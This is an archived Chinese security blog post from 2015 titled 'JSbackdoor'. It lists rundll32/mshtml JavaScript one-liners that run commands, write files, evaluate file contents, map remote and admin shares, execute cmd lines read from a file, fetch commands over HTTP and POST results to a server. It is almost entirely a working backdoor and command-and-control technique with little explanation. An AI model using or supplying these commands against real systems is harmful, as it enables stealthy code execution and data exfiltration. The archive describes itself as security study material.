---
title: JSbackdoor
author: Ridter
blog_name: Evi1cg's blog
blog_url: https://evi1cg.me/
source_url: https://evi1cg.me/archives/121.html
published_at: '2015-12-18'
archived_at: '2026-12-29'
category: 99-uncategorized
tags:
- js
- backdoor
summary: //Execute A Command1rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";document.write();new%20ActiveXObject("WScript.Shell").Run("calc");
  //Write To A Fil...
license: 版权归原作者所有
content_hash: sha256:f31692b1c5aa68dce06225feb61d4adef3d9c80542882e5d23ac3a4e61ddac6b
---

> **原文标题**：JSbackdoor
> **作者 / 博客**：Ridter（[Evi1cg's blog](https://evi1cg.me/)）
> **原文链接**：<https://evi1cg.me/archives/121.html>
> **发布日期**：2015-12-18 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

//Execute A Command

```arduino
rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";document.write();new%20ActiveXObject("WScript.Shell").Run("calc");
```

//Write To A File

```gauss
rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";fso=new%20ActiveXObject("Scripting.FileSystemObject");a=fso.CreateTextFile("c:\\Temp\\testfile.txt",true);a.WriteLine("Test");a.Close();self.close;
```

//Read and Execute From A File

```javascript
rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";document.write();fso=new%20ActiveXObject("Scripting.FileSystemObject");f=fso.OpenTextFile("c:\\Temp\\testfile.txt",1);eval((f.ReadAll()));
```

//Map A Remote Share (WEBDAV)

```arduino
rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";n=new%20ActiveXObject('WScript.Network');n.MapNetworkDrive("S:","https://live.sysinternals.com");self.close;
```

//Map A Local Share

```arduino
rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";n=new%20ActiveXObject('WScript.Network');n.MapNetworkDrive("S:","\\\\Localhost\\c$");self.close;
```

//Read and Execute Commands From A File

```perl
rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";document.write();fso=new%20ActiveXObject("Scripting.FileSystemObject");f=fso.OpenTextFile("c:\\Temp\\Commands.txt",1);while(!f.AtEndOfStream){t=new%20ActiveXObject("WScript.Shell");t.Run("cmd%20/c%20"%20+%20f.ReadLine(),null,true);};
```

//Retrieve Commands From HTTP

```accesslog
rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";document.write();h=new%20ActiveXObject("WinHttp.WinHttpRequest.5.1");h.Open("GET","http://127.0.0.1/a.txt",false);h.Send();B=h.ResponseText;alert(B);
```

//POST results back to Server

```accesslog
rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";document.write();h=new%20ActiveXObject("WinHttp.WinHttpRequest.5.1");h.Open("POST","http://127.0.0.1:8081/a.php",false);h.Send("Stuff");
```
